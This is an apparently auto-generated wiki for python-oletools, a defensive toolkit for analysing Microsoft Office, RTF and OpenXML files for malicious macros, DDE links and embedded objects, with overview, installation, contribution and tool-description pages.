# Page: Overview

# Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [oletools/README.html](oletools/README.html)
- [oletools/README.rst](oletools/README.rst)

</details>



The python-oletools package is a comprehensive suite of Python tools designed for analyzing Microsoft Office files and other document formats to detect malicious content such as macros, embedded objects, and suspicious indicators. It primarily focuses on malware analysis, digital forensics, and debugging of document files.

For installation instructions, see [Installation Guide](#1.1). If you're interested in contributing to the project, refer to [Contributing to oletools](#1.2).

## Purpose and Scope

Oletools serves as a specialized toolset for security professionals, providing capabilities to:

1. Analyze Microsoft OLE2 files (Compound File Binary Format)
2. Examine RTF (Rich Text Format) files for embedded objects
3. Parse OpenXML (OOXML) documents (MS Office 2007+ files)
4. Detect, extract, and analyze potentially malicious content like VBA macros, Excel 4 (XLM) macros, embedded objects, and DDE links

The tools are designed to be used independently via command-line interfaces or integrated together as Python modules within larger security frameworks and analysis pipelines.

Sources: [README.md:7-17](), [oletools/README.rst:6-20]()

## System Architecture

Python-oletools consists of several interconnected components organized into functional groups. The following diagram illustrates the main components and their relationships:

**Python-Oletools Component Architecture**

```mermaid
graph TD
    subgraph "Core Analysis Tools"
        olevba["olevba - VBA Macro Analysis"]
        oleid["oleid - OLE Security Indicators"]
        mraptor["mraptor - Malicious Macro Detection"]
        msodde["msodde - DDE Link Analysis"]
        pyxswf["pyxswf - Flash Content Analysis"]
        oleobj["oleobj - Embedded Object Extraction"]
        rtfobj["rtfobj - RTF Object Analysis"]
    end

    subgraph "Structure Analysis Tools"
        olebrowse["olebrowse - OLE Browser"]
        olemeta["olemeta - Metadata Extraction"]
        oletimes["oletimes - OLE Timestamps"]
        oledir["oledir - Directory Entries"]
        olemap["olemap - Sector Map"]
    end

    subgraph "Core Libraries"
        ftguess["ftguess - File Type Detection"]
        ooxml["ooxml - OpenXML Parsing"]
        crypto["crypto - Decryption Support"]
        clsid["common/clsid - CLSID Database"]
        log_helper["log_helper - Logging"]
    end

    %% Core dependencies
    ftguess --> olevba
    ftguess --> oleid
    ftguess --> rtfobj
    ooxml --> olevba
    ooxml --> msodde
    crypto --> olevba
    crypto --> msodde
    clsid --> oleid
    clsid --> oleobj
    log_helper --> olevba
    log_helper --> oleid
    log_helper --> mraptor

    %% Tool relationships
    olevba --> mraptor
    oleid --> olevba
    oleid --> mraptor
    oleid --> pyxswf
    
    %% External library
    olefile["olefile (external)"] --> olevba
    olefile --> oleid
    olefile --> olebrowse
    olefile --> olemeta
    olefile --> oletimes
    olefile --> oledir
    olefile --> olemap
```

Sources: [README.md:80-99](), [oletools/README.rst:115-154]()

### Core Components

The oletools package is organized into two main tool categories:

1. **Malicious Document Analysis Tools**: These tools focus on detecting and extracting potentially malicious content:
   - `olevba`: Extracts and analyzes VBA macros from MS Office documents
   - `oleid`: Detects security indicators in OLE and OpenXML files
   - `mraptor`: Identifies potentially malicious VBA macros
   - `msodde`: Extracts Dynamic Data Exchange (DDE) links
   - `pyxswf`: Detects and analyzes embedded Flash (SWF) objects
   - `oleobj`: Extracts embedded objects from OLE files
   - `rtfobj`: Extracts embedded objects from RTF files

2. **Structure Analysis Tools**: These tools analyze the internal structure of OLE files:
   - `olebrowse`: GUI to browse OLE files and view individual data streams
   - `olemeta`: Extracts metadata properties from OLE files
   - `oletimes`: Extracts creation and modification timestamps
   - `oledir`: Displays directory entries including free and orphaned entries
   - `olemap`: Displays a map of sectors in an OLE file

3. **Supporting Libraries**:
   - `ftguess`: Identifies file formats and containers
   - `ooxml`: Handles OpenXML parsing
   - `crypto`: Provides decryption support
   - `clsid`: Database of known Class IDs for object identification
   - `log_helper`: Common logging functionality

Sources: [README.md:80-99](), [oletools/README.rst:115-154]()

## Analysis Pipeline

The following diagram illustrates how documents are processed through the oletools analysis pipeline:

**Document Analysis Flow**

```mermaid
flowchart TD
    Input["Input Document"] --> FileTypeDetection["File Type Detection\n(ftguess)"]
    
    FileTypeDetection --> IsOLE{"Is OLE?"}
    FileTypeDetection --> IsOpenXML{"Is OpenXML?"}
    FileTypeDetection --> IsRTF{"Is RTF?"}
    
    IsOLE -->|"Yes"| OLEAnalysis["OLE Analysis"]
    IsOpenXML -->|"Yes"| OpenXMLAnalysis["OpenXML Analysis"]
    IsRTF -->|"Yes"| RTFAnalysis["RTF Analysis"]
    
    OLEAnalysis --> VBAExtraction["VBA Macro Extraction\n(olevba)"]
    OLEAnalysis --> ObjectExtraction["Embedded Object Extraction\n(oleobj)"]
    OLEAnalysis --> StructureAnalysis["Structure Analysis\n(oledir/olemap)"]
    OLEAnalysis --> MetadataExtraction["Metadata Extraction\n(olemeta)"]
    
    OpenXMLAnalysis --> ZipExtraction["Extract ZIP Components\n(ooxml)"]
    ZipExtraction --> VBABinExtraction["Extract vbaProject.bin"]
    ZipExtraction --> XMLParsing["Parse XML Content\n(msodde)"]
    VBABinExtraction --> VBAExtraction
    
    RTFAnalysis --> RTFParsing["Parse RTF Structure\n(rtfobj)"]
    RTFParsing --> ObjectExtractionRTF["Extract Embedded Objects"]
    
    VBAExtraction --> DeobfuscationAnalysis["Deobfuscate & Analyze"]
    DeobfuscationAnalysis --> MacroRaptor["Detect Malicious Patterns\n(mraptor)"]
    DeobfuscationAnalysis --> DetectAutoExec["Auto-Execute Detection"]
    DeobfuscationAnalysis --> DetectSuspicious["Suspicious Code Detection"]
    
    ObjectExtraction --> FlashDetection["Flash Object Analysis\n(pyxswf)"]
    
    VBAExtraction --> SecurityIndicators["Security Indicators\n(oleid)"]
    ObjectExtraction --> SecurityIndicators
    MetadataExtraction --> SecurityIndicators
    FlashDetection --> SecurityIndicators
    MacroRaptor --> SecurityIndicators
```

Sources: [README.md:80-90](), [oletools/README.rst:115-137]()

## File Format Support

Oletools supports a diverse range of file formats, with different tools specialized for specific formats:

**File Format Support Matrix**

| Tool | OLE Files (.doc/.xls/.ppt) | OpenXML Files (.docx/.xlsx/.pptx) | RTF Files (.rtf) | Flat XML | XLM Macros | MSI | XPS |
|------|:--------------------------:|:---------------------------------:|:----------------:|:--------:|:----------:|:---:|:---:|
| olevba | ✓ | ✓ | | ✓ | ✓ | | |
| oleid | ✓ | ✓ | | | | | |
| mraptor | ✓ | ✓ | | | ✓ | | |
| msodde | ✓ | ✓ | ✓ | ✓ | | | |
| pyxswf | ✓ | | ✓ | | | | |
| oleobj | ✓ | ✓ | | | | | |
| rtfobj | | | ✓ | | | | |
| olebrowse | ✓ | | | | | | |
| olemeta | ✓ | | | | | | |
| oletimes | ✓ | | | | | | |
| oledir | ✓ | | | | | | |
| olemap | ✓ | | | | | | |
| ftguess | ✓ | ✓ | ✓ | ✓ | | ✓ | ✓ |

Recent versions have expanded format support to include:
- XLSB (Binary Excel)
- PowerPoint formats
- XPS (XML Paper Specification)
- OneNote
- PNG images (for format detection)
- MSI installer packages

Sources: [README.md:36-59](), [oletools/README.rst:41-57]()

## Threat Detection Capabilities

The following diagram illustrates the threat detection capabilities across the oletools suite:

**Threat Detection Capabilities**

```mermaid
graph TD
    subgraph "Detectable Threats"
        Macros["VBA Macros"]
        XLM["XLM Macros"]
        DDE["DDE Links"]
        Flash["Flash Objects"]
        Objects["Embedded Objects"]
        External["External References"]
        Encrypted["Encrypted Content"]
    end
    
    subgraph "Detection Tools"
        olevba["olevba"]
        mraptor["mraptor"]
        msodde["msodde"]
        pyxswf["pyxswf"]
        oleobj["oleobj"]
        rtfobj["rtfobj"]
        oleid["oleid"]
        crypto["crypto"]
    end
    
    Macros --- olevba
    Macros --- mraptor
    Macros --- oleid
    
    XLM --- olevba
    XLM --- oleid
    
    DDE --- msodde
    DDE --- oleid
    
    Flash --- pyxswf
    Flash --- oleid
    
    Objects --- oleobj
    Objects --- rtfobj
    Objects --- oleid
    
    External --- oleid
    External --- msodde
    
    Encrypted --- crypto
    Encrypted --- oleid
```

Key detection capabilities include:
- VBA and XLM macro extraction and analysis
- Malicious macro behavior detection
- Dynamic Data Exchange (DDE) link extraction
- Embedded object extraction and analysis
- Flash object detection
- OLE Package content analysis
- External reference identification
- Encrypted content handling

Sources: [README.md:16-17](), [README.md:80-90](), [oletools/README.rst:19-20](), [oletools/README.rst:115-137]()

## Usage and Integration

Oletools provides multiple interfaces for usage and integration:

**Integration and Usage Interfaces**

```mermaid
flowchart TD
    subgraph "User Interfaces"
        CLI["Command Line Interface"]
        API["Python API"]
        GUI["GUI Tools (olebrowse)"]
    end
    
    subgraph "Installation Methods"
        pip["pip install oletools[full]"]
        gitInstall["pip install from GitHub"]
        setup["python setup.py install"]
    end
    
    pip --> CLI
    gitInstall --> CLI
    setup --> API
    
    CLI --> Tools
    API --> Tools
    GUI --> olebrowse
    
    subgraph "Tools"
        olevba["olevba"]
        oleid["oleid"]
        mraptor["mraptor"]
        msodde["msodde"]
        rtfobj["rtfobj"]
        oleobj["oleobj"]
        pyxswf["pyxswf"]
        olebrowse["olebrowse"]
        others["... other tools"]
    end
    
    subgraph "Integration Examples"
        MailFilters["Mail Filters\n(MacroMilter, olefy)"]
        Sandboxes["Sandboxes\n(Joe Sandbox, CAPE, etc.)"]
        ForensicsTools["Forensics Tools\n(Viper, REMnux, etc.)"]
        SecurityPlatforms["Security Platforms\n(TheHive/Cortex, etc.)"]
    end
    
    Tools --> MailFilters
    Tools --> Sandboxes
    Tools --> ForensicsTools
    Tools --> SecurityPlatforms
```

Oletools can be used in several ways:

1. **Command Line Interface**:
   - Each tool can be run from the command line
   - Example: `olevba suspicious_document.doc`

2. **Python API**:
   - Import and use oletools modules in Python scripts
   - Integrate with custom analysis pipelines

3. **Integration with Security Tools**:
   - Used by numerous security platforms, sandboxes, and forensic tools
   - Can be incorporated into email security gateways

Sources: [README.md:167-182](), [README.md:102-161](), [oletools/README.rst:220-243](), [oletools/README.rst:156-218]()

## Ecosystem Impact

Oletools has become a foundational component in the document security analysis ecosystem, with integration into more than 50 security tools and platforms including:

- Malware analysis sandboxes (CAPE, Joe Sandbox, Hybrid-Analysis, etc.)
- Security platforms (Cortex XSOAR, TheHive, etc.)
- Email security solutions (MacroMilter, mailcow, etc.)
- Forensic toolkits (REMnux, TSUGURI Linux, etc.)
- Malware repositories (MalwareBazaar, malshare.io, etc.)

This widespread adoption demonstrates the value and reliability of oletools in real-world security applications.

Sources: [README.md:102-164](), [oletools/README.rst:156-218]()

---

# Page: Installation Guide

# Installation Guide

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [INSTALL.txt](INSTALL.txt)
- [install.bat](install.bat)
- [oletools/doc/Install.html](oletools/doc/Install.html)
- [oletools/doc/Install.md](oletools/doc/Install.md)
- [oletools/doc/License.html](oletools/doc/License.html)
- [oletools/doc/License.md](oletools/doc/License.md)
- [oletools/doc/oleid.html](oletools/doc/oleid.html)
- [oletools/doc/oletimes.html](oletools/doc/oletimes.html)
- [oletools/doc/pyxswf.html](oletools/doc/pyxswf.html)

</details>



This document provides detailed instructions for installing the python-oletools package on various operating systems. Python-oletools is a collection of tools for analyzing Microsoft Office files for suspicious content, with a focus on detecting malicious macros and embedded objects.

For information about usage of specific tools after installation, see the respective tool documentation pages listed under [Core Analysis Tools](#2).

## System Requirements

Python-oletools can be installed on any platform that supports Python. The recommended Python version is the latest Python 3.x (currently 3.12). While Python 2.7 is still supported for the moment, it reached end of life in 2020 and transitioning to Python 3 is highly recommended.

```mermaid
flowchart TD
    subgraph "Prerequisites"
        Python["Python Interpreter\n3.12 (recommended)\nor 3.x\nor 2.7 (legacy)"]
        PIP["pip or pipx\n(package installers)"]
        
        Python --> PIP
    end
    
    subgraph "Installation Methods"
        Standard["Standard Installation\npip install oletools"]
        Full["Full Installation\npip install oletools[full]"]
        Development["Development Version\npip install from GitHub"]
        Offline["Offline Installation\npip install downloaded archive"]
        Setup["Manual Installation\npython setup.py install"]
    end
    
    PIP --> Standard
    PIP --> Full
    PIP --> Development
    PIP --> Offline
    Python --> Setup
```

Sources: [INSTALL.txt:4-10](), [oletools/doc/Install.md:5-10]()

## Installation Methods

### Recommended Installation: Using pip

Pip is included with Python since versions 2.7.9 and 3.4. If you don't have pip installed, either upgrade Python or visit https://pip.pypa.io/en/stable/installing/ for installation instructions.

#### Standard Installation (Linux, Mac OSX, Unix)

To install the latest release version of oletools with its core dependencies:

```
sudo -H pip install -U oletools
```

Replace `pip` with `pip3` or `pip2` to install on a specific Python version.

For some Linux distributions that restrict system-wide Python package installation using pip, pipx can be used as an alternative:

```
pipx install oletools
```

#### Full Installation with Optional Dependencies

To install oletools with all optional dependencies (such as XLMMacroDeobfuscator):

```
sudo -H pip install -U oletools[full]
```

#### Windows Installation

For Windows systems, run the following command in a Command Prompt window:

```
pip install -U oletools
```

For a full installation with all dependencies:

```
pip install -U oletools[full]
```

**Note**: When using Python 3 on Windows, you may need to open Command Prompt with Administrator privileges. If this is not possible, you can install for the current user only:

```
pip3 install -U --user oletools
```

Sources: [INSTALL.txt:11-56](), [oletools/doc/Install.md:12-73]()

### Installing the Development Version

If you need the latest features or fixes that are not yet part of a release:

#### Linux, Mac OSX, Unix
```
sudo -H pip install -U https://github.com/decalage2/oletools/archive/master.zip
```

#### Windows
```
pip install -U https://github.com/decalage2/oletools/archive/master.zip
```

Note: The development version lacks optional dependencies which must be installed separately.

Sources: [INSTALL.txt:62-90](), [oletools/doc/Install.md:76-108]()

### Offline Installation

For systems without internet access:

1. Download the oletools archive on a machine with internet access:
   - Latest stable version: from https://pypi.org/project/oletools/ or https://github.com/decalage2/oletools/releases
   - Development version: https://github.com/decalage2/oletools/archive/master.zip

2. Copy the archive file to the target computer.

3. Run the appropriate installation command:

   **Linux, Mac OSX, Unix**:
   ```
   sudo -H pip install -U oletools.zip
   ```

   **Windows**:
   ```
   pip install -U oletools.zip
   ```

Where `oletools.zip` is the filename of the downloaded archive.

Sources: [INSTALL.txt:92-112](), [oletools/doc/Install.md:110-130]()

### Manual Installation Using setup.py

If pip is not available, you can use the setup.py script directly:

1. Download the oletools archive from:
   - Latest stable version: https://github.com/decalage2/oletools/releases
   - Development version: https://github.com/decalage2/oletools/archive/master.zip

2. Extract the archive and navigate to the oletools directory in a terminal or command prompt.

3. Run the installation command:

   **Linux, Mac OSX, Unix**:
   ```
   sudo -H python setup.py install
   ```

   **Windows**:
   ```
   python setup.py install
   ```

**Note**: This method does not automatically create command-line scripts.

Sources: [INSTALL.txt:115-138](), [oletools/doc/Install.md:133-156](), [install.bat]()

## Installation Path and Command-Line Scripts

Since version 0.50, pip automatically creates command-line scripts to run all the oletools from any directory. On Linux/Mac, these scripts are typically placed in `/usr/local/bin`. On Windows, they are added to the Python Scripts directory, which is usually in your system PATH.

```mermaid
flowchart TD
    subgraph "Installation Process"
        PIP["pip install oletools"]
        Package["Python Package\n(oletools modules)"]
        Scripts["Command-line Scripts\n(olevba, mraptor, oleid, etc.)"]
        
        PIP --> Package
        PIP --> Scripts
    end
    
    subgraph "Usage Methods"
        CLI["Command-Line Interface\nMost common usage"]
        API["Python API\nFor integration in other applications"]
        
        Scripts --> CLI
        Package --> API
    end
    
    subgraph "Available Tools"
        olevba["olevba\nVBA Macro Analysis"]
        oleid["oleid\nSecurity Indicators"]
        mraptor["mraptor\nMalicious Macro Detection"]
        msodde["msodde\nDDE Link Analysis"]
        rtfobj["rtfobj\nRTF Object Analysis"]
        oleobj["oleobj\nEmbedded Object Extraction"]
        others["Other Tools\n(pyxswf, olebrowse, oledir, etc.)"]
        
        CLI --> olevba
        CLI --> oleid
        CLI --> mraptor
        CLI --> msodde
        CLI --> rtfobj
        CLI --> oleobj
        CLI --> others
    end
```

Sources: [INSTALL.txt:36-38](), [INSTALL.txt:58-59](), [oletools/doc/Install.md:44-45](), [oletools/doc/Install.md:72-73]()

## Verifying Installation

After installation, you can verify that the package is correctly installed by running one of the command-line tools, such as `oleid`:

```
oleid --help
```

This should display the help information for the oleid tool. If the command is not found, check that the installation directory is in your system PATH.

## Installation Comparison Table

| Installation Method | Command | Notes |
|---------------------|---------|-------|
| Standard (pip) | `pip install -U oletools` | Core functionality only |
| Full (pip) | `pip install -U oletools[full]` | Includes all optional dependencies |
| Alternative (pipx) | `pipx install oletools` | Creates isolated environment |
| Development version | `pip install -U https://github.com/decalage2/oletools/archive/master.zip` | Latest features but may be unstable |
| Offline | `pip install -U oletools.zip` | For systems without internet access |
| Manual (setup.py) | `python setup.py install` | When pip is unavailable; no command-line scripts created |

Sources: [INSTALL.txt](), [oletools/doc/Install.md]()

## Troubleshooting

If you encounter issues during installation:

1. **Permission Errors**: 
   - On Linux/Mac: Use `sudo` or install with the `--user` flag
   - On Windows: Run Command Prompt as Administrator or use the `--user` flag

2. **Missing Dependencies**:
   - If you installed using the standard method and require additional dependencies, reinstall using the `[full]` option

3. **Command Not Found**:
   - Ensure the installation directory is in your PATH
   - Try using the full path to the command
   - If installed using setup.py, command-line scripts may not be created automatically

4. **Python Version Conflicts**:
   - Specify the Python version explicitly: `pip3 install -U oletools` for Python 3

Sources: [INSTALL.txt:94-100](), [install.bat:94-98]()

For additional assistance or to report installation issues, see the [Contributing to oletools](#1.2) page.

---

# Page: Contributing to oletools

# Contributing to oletools

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/doc/Contribute.html](oletools/doc/Contribute.html)
- [oletools/doc/Contribute.md](oletools/doc/Contribute.md)
- [oletools/doc/olebrowse.html](oletools/doc/olebrowse.html)
- [oletools/doc/olemeta.html](oletools/doc/olemeta.html)
- [oletools/doc/rtfobj.html](oletools/doc/rtfobj.html)

</details>



This document provides guidelines for developers who want to contribute to the oletools project. It covers how to report issues, suggest improvements, and submit code contributions. For information about installing and using oletools, see [Installation Guide](#1.1).

## Overview of Contributing Process

The python-oletools package is an open-source project that welcomes contributions from the community. Whether you're reporting bugs, suggesting improvements, or contributing code, your help is appreciated. This page will guide you through the process of contributing to oletools.

```mermaid
flowchart TD
    subgraph "Ways to Contribute"
        Issues["Report Issues"]
        Suggestions["Suggest Improvements"]
        Code["Contribute Code"]
        Documentation["Improve Documentation"]
        Testing["Test and Report"]
    end
    
    Issues --> GithubIssues["GitHub Issues Tracker"]
    Suggestions --> GithubIssues
    Code --> ForkRepo["Fork Repository"]
    ForkRepo --> CreateBranch["Create Branch"]
    CreateBranch --> MakeChanges["Make Changes"]
    MakeChanges --> TestChanges["Test Changes"]
    TestChanges --> PullRequest["Submit Pull Request"]
    Documentation --> PullRequest
    Testing --> GithubIssues
```

Sources: `oletools/doc/Contribute.md`

## Reporting Issues and Suggesting Improvements

If you've found a bug or have a suggestion for improving oletools, there are several ways to share your feedback:

1. **GitHub Issues**: The preferred method is to use the [GitHub issue reporting page](https://github.com/decalage2/oletools/issues). When reporting issues, please provide:
   - A clear description of the problem
   - Steps to reproduce the issue
   - Information about your environment (OS, Python version, oletools version)
   - Sample files (if applicable and safe to share)

2. **Direct Contact**: You can also contact the main author directly through their contact page.

3. **Discussion Forum**: For general questions or discussions about oletools, you can use GitHub Discussions.

Sources: `oletools/doc/Contribute.md`

## Contributing Code

To contribute code to the oletools project, you'll need to:

1. **Fork the Repository**: Create your own fork of the [oletools repository](https://github.com/decalage2/oletools)
2. **Create a Branch**: Make a new branch for your specific contribution
3. **Implement Your Changes**: Make your code changes in your branch
4. **Test Your Changes**: Ensure your changes don't break existing functionality
5. **Submit a Pull Request**: Create a pull request to propose merging your changes into the main repository

```mermaid
flowchart LR
    subgraph "Contribution Workflow"
        Fork["Fork Repository"] --> Clone["Clone to Local"]
        Clone --> Branch["Create Branch"]
        Branch --> Code["Make Changes"]
        Code --> Test["Test Changes"]
        Test --> Commit["Commit Changes"]
        Commit --> Push["Push to GitHub"]
        Push --> PR["Submit Pull Request"]
        PR --> Review["Review Process"]
        Review --> Merge["Merge into Main"]
    end
```

Sources: `oletools/doc/Contribute.md`

## Understanding the Codebase Structure

Before contributing to oletools, it's helpful to understand how the codebase is organized. The following diagram shows the main components and their relationships:

```mermaid
graph TD
    subgraph "Core Analysis Tools"
        olevba["olevba - VBA Macro Analysis"]
        oleid["oleid - OLE Security Indicators"]
        mraptor["mraptor - Malicious Macro Detection"]
        msodde["msodde - DDE Link Analysis"]
        pyxswf["pyxswf - Flash Content Analysis"]
        oleobj["oleobj - Embedded Object Extraction"]
        rtfobj["rtfobj - RTF Object Analysis"]
    end

    subgraph "File Structure Analysis Tools"
        olebrowse["olebrowse - OLE Browser"]
        olemeta["olemeta - Metadata Extraction"]
        oletimes["oletimes - OLE Timestamps"]
        oledir["oledir - Directory Entries"]
        olemap["olemap - Sector Map"]
    end

    subgraph "Core Libraries"
        ftguess["ftguess - File Type Detection"]
        ooxml["ooxml - OpenXML Parsing"]
        crypto["crypto - Decryption Support"]
        clsid["common/clsid - CLSID Database"]
        log_helper["log_helper - Logging"]
    end

    ftguess --> olevba
    ftguess --> oleid
    ftguess --> rtfobj
    ooxml --> olevba
    ooxml --> msodde
    crypto --> olevba
    crypto --> msodde
    clsid --> oleid
    clsid --> oleobj
    log_helper --> olevba
    log_helper --> oleid
    log_helper --> mraptor

    olevba --> mraptor
    oleid --> olevba
    oleid --> mraptor
    oleid --> pyxswf
```

### File Format Support

When contributing to oletools, it's important to understand which file formats are supported by different tools:

```mermaid
graph LR
    subgraph "File Formats"
        OLE["OLE Files\n.doc/.xls/.ppt"]
        OpenXML["OpenXML Files\n.docx/.xlsx/.pptx"]
        RTF["RTF Files\n.rtf"]
        Flat["Flat XML\n.xml"]
        XLM["XLM Macros"]
    end
    
    subgraph "Tool Support"
        olevba_tool["olevba"]
        oleid_tool["oleid"]
        msodde_tool["msodde"]
        rtfobj_tool["rtfobj"]
        oleobj_tool["oleobj"]
        mraptor_tool["mraptor"]
        pyxswf_tool["pyxswf"]
    end
    
    olevba_tool --- OLE
    olevba_tool --- OpenXML
    olevba_tool --- Flat
    olevba_tool --- XLM
    
    oleid_tool --- OLE
    oleid_tool --- OpenXML
    
    msodde_tool --- OLE
    msodde_tool --- OpenXML
    msodde_tool --- RTF
    msodde_tool --- Flat
    
    rtfobj_tool --- RTF
    
    oleobj_tool --- OLE
    oleobj_tool --- OpenXML
    
    mraptor_tool --- OLE
    mraptor_tool --- OpenXML
    mraptor_tool --- XLM
    
    pyxswf_tool --- OLE
    pyxswf_tool --- RTF
```

Sources: System architecture diagrams provided in the prompt

## Coding Guidelines

When contributing code to oletools, please follow these guidelines:

1. **Python Compatibility**: Ensure your code works with both Python 2.7 and Python 3.x
2. **Code Style**: Follow PEP 8 guidelines for Python code style
3. **Documentation**: Document your code with docstrings and comments
4. **Error Handling**: Implement proper error handling with informative error messages
5. **Dependencies**: Minimize external dependencies to keep the project lightweight
6. **Testing**: Include tests for new functionality

## Testing Your Contributions

Before submitting a pull request, test your changes thoroughly:

1. **Manual Testing**: Run the tools with various test files to verify functionality
2. **Edge Cases**: Test with unusual or edge-case input files
3. **Compatibility**: Test on different platforms and Python versions if possible

## Documentation Contributions

Improvements to documentation are highly valuable:

1. **Tool Documentation**: Update or create documentation for specific tools
2. **Usage Examples**: Add practical examples of how to use the tools
3. **Wiki Pages**: Improve the project's wiki pages
4. **Comments**: Ensure code is well-commented for future contributors

## Common Contribution Areas

The following areas particularly welcome contributions:

1. **File Format Support**: Extending support for additional file formats
2. **Detection Capabilities**: Improving detection of malicious content
3. **Performance Optimization**: Making the tools faster and more efficient
4. **User Interface**: Enhancing command-line interfaces or GUI tools
5. **Documentation**: Improving user and developer documentation

The following table shows the main tools and their potential enhancement areas:

| Tool | Description | Potential Enhancement Areas |
|------|-------------|---------------------------|
| olevba | VBA Macro Analysis | Improved macro deobfuscation, better detection of evasion techniques |
| oleid | OLE Security Indicators | Additional security indicators, improved reporting format |
| mraptor | Malicious Macro Detection | Enhanced detection rules, false positive reduction |
| msodde | DDE Link Analysis | Support for additional formats, deeper DDE analysis |
| rtfobj | RTF Object Analysis | Handling of complex RTF obfuscation, improved extraction |
| oleobj | Embedded Object Extraction | Additional object type support, better metadata extraction |
| pyxswf | Flash Content Analysis | Enhanced SWF analysis, detection of malicious Flash objects |

## Conclusion

Your contributions help make oletools better for everyone. Whether you're reporting bugs, suggesting improvements, or contributing code, your help is appreciated. If you have any questions about contributing, please open an issue on GitHub or contact the project maintainer.

Thank you for your interest in contributing to oletools!

---

# Page: Core Analysis Tools

# Core Analysis Tools

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [oletools/README.html](oletools/README.html)
- [oletools/README.rst](oletools/README.rst)
- [oletools/ezhexviewer.py](oletools/ezhexviewer.py)
- [oletools/olebrowse.py](oletools/olebrowse.py)
- [oletools/oleid.py](oletools/oleid.py)
- [oletools/olemeta.py](oletools/olemeta.py)
- [oletools/oletimes.py](oletools/oletimes.py)
- [oletools/pyxswf.py](oletools/pyxswf.py)

</details>



The Core Analysis Tools in oletools are a suite of specialized utilities designed to analyze and detect potentially malicious content in Microsoft Office documents and related file formats. These tools form the primary analysis capabilities of the oletools package, focusing on revealing security threats such as macros, embedded objects, and suspicious code patterns in OLE and Office files.

For information about file structure analysis tools like oledir and olemap, see [OLE File Structure Analysis](#3.1). For details about the underlying libraries that power these tools, see [Internal Components](#4).

## Overview of Core Analysis Tools

The oletools package provides several core analysis tools, each with a specific purpose:

```mermaid
graph TD
    subgraph "Core Analysis Tools"
        oleid["oleid - Security Indicators<br>Provides a summary of security characteristics"]
        olevba["olevba - VBA Macro Analysis<br>Extracts and analyzes VBA Macros"]
        mraptor["mraptor - Malicious Macro Detection<br>Specifically detects malicious patterns in macros"]
        msodde["msodde - DDE Link Analysis<br>Detects and extracts DDE/DDEAUTO links"]
        pyxswf["pyxswf - Flash Content Analysis<br>Detects and extracts Flash objects"]
        oleobj["oleobj - Object Extraction<br>Extracts embedded objects from OLE files"]
        rtfobj["rtfobj - RTF Object Extraction<br>Extracts objects from RTF files"]
    end

    style oleid fill:#f9f9f9,stroke:#333
    style olevba fill:#f9f9f9,stroke:#333
    style mraptor fill:#f9f9f9,stroke:#333
    style msodde fill:#f9f9f9,stroke:#333
    style pyxswf fill:#f9f9f9,stroke:#333
    style oleobj fill:#f9f9f9,stroke:#333
    style rtfobj fill:#f9f9f9,stroke:#333
```

Sources: [README.md:80-91](), [oletools/README.rst:116-138]()

## Analysis Pipeline

The Core Analysis Tools work together in a pipeline that processes Office documents systematically:

```mermaid
flowchart TD
    Input["Input File"] --> FileTypeDetection["File Type Detection (ftguess)"]
    
    FileTypeDetection --> RouteAnalysis["Route to appropriate analysis"]
    
    RouteAnalysis --> OLEAnalysis["OLE Analysis"]
    RouteAnalysis --> OpenXMLAnalysis["OpenXML Analysis"]
    RouteAnalysis --> RTFAnalysis["RTF Analysis"]
    
    OLEAnalysis --> ExtractVBA["Extract VBA (olevba)"]
    OpenXMLAnalysis --> ExtractOOXML["Extract from OOXML (olevba)"]
    RTFAnalysis --> ExtractRTFObj["Extract objects (rtfobj)"]
    
    ExtractVBA --> AnalyzeMacros["Analyze macros (mraptor)"]
    ExtractOOXML --> AnalyzeMacros
    
    OLEAnalysis --> ExtractObjects["Extract embedded objects (oleobj)"]
    ExtractObjects --> AnalyzeObjects["Analyze objects"]
    
    ExtractRTFObj --> AnalyzeObjects
    
    AnalyzeMacros --> SecurityReport["Security indicators (oleid)"]
    AnalyzeObjects --> SecurityReport
    
    OLEAnalysis --> CheckDDE["Check for DDE links (msodde)"]
    OpenXMLAnalysis --> CheckDDE
    RTFAnalysis --> CheckDDE
    
    CheckDDE --> SecurityReport
    
    OLEAnalysis --> CheckFlash["Check for Flash objects (pyxswf)"]
    RTFAnalysis --> CheckFlash
    
    CheckFlash --> SecurityReport
```

Sources: [README.md:80-91](), [oleid.py:295-305]()

## File Format Support Matrix

The Core Analysis Tools support various file formats. Here's a compatibility matrix:

| Tool | OLE Files<br>(.doc/.xls/.ppt) | OpenXML Files<br>(.docx/.xlsx/.pptx) | RTF Files | Flat XML | XLM Macros |
|------|:-----------------------------:|:------------------------------------:|:---------:|:--------:|:----------:|
| oleid | ✓ | ✓ | ✓ | | |
| olevba | ✓ | ✓ | | ✓ | ✓ |
| mraptor | ✓ | ✓ | | | ✓ |
| msodde | ✓ | ✓ | ✓ | ✓ | |
| pyxswf | ✓ | | ✓ | | |
| oleobj | ✓ | ✓ | | | |
| rtfobj | | | ✓ | | |

Sources: [oleid.py:272-279](), [README.md:82-91]()

## Detailed Tool Descriptions

### oleid - OLE Security Indicators

oleid is a tool that analyzes files to identify key security characteristics that are commonly found in malicious documents. It serves as a quick triage tool, providing a summary of potential security risks.

```mermaid
graph LR
    subgraph "oleid Indicators"
        ftype["File Type Detection"]
        encryption["Encryption Check"]
        macros["Macro Detection<br>(VBA + XLM)"]
        extrels["External Relationships"]
        objpool["ObjectPool Detection"]
        flash["Flash Objects"]
    end
    
    File --> oleid
    oleid --> ftype
    oleid --> encryption
    oleid --> macros
    oleid --> extrels
    oleid --> objpool
    oleid --> flash
    
    macros --> mraptor["Run mraptor for detailed<br>macro analysis"]
    macros --> olevba["Run olevba for macro<br>extraction and analysis"]
```

Key features:
- Identifies file format and container type
- Detects encryption
- Checks for VBA and XLM macros
- Identifies external relationships
- Detects ObjectPool storage (indicator of embedded objects)
- Scans for Flash objects
- Assigns risk levels to each indicator

Sources: [oleid.py:111-131](), [oleid.py:207-307]()

### olevba - VBA Macro Analysis

olevba is a tool to extract and analyze VBA macros from Office files. It can process both OLE and OpenXML formats.

Key capabilities:
- Extracts VBA macro source code from:
  - OLE files (e.g., .doc, .xls)
  - OpenXML files (e.g., .docx, .xlsx)
  - Flat XML files
- Detects and extracts XLM/Excel 4 macros
- Detects suspicious VBA patterns commonly used in malware
- Detects Auto-Execute functions
- Can decompress compressed macros
- Supports password-protected documents when password is known

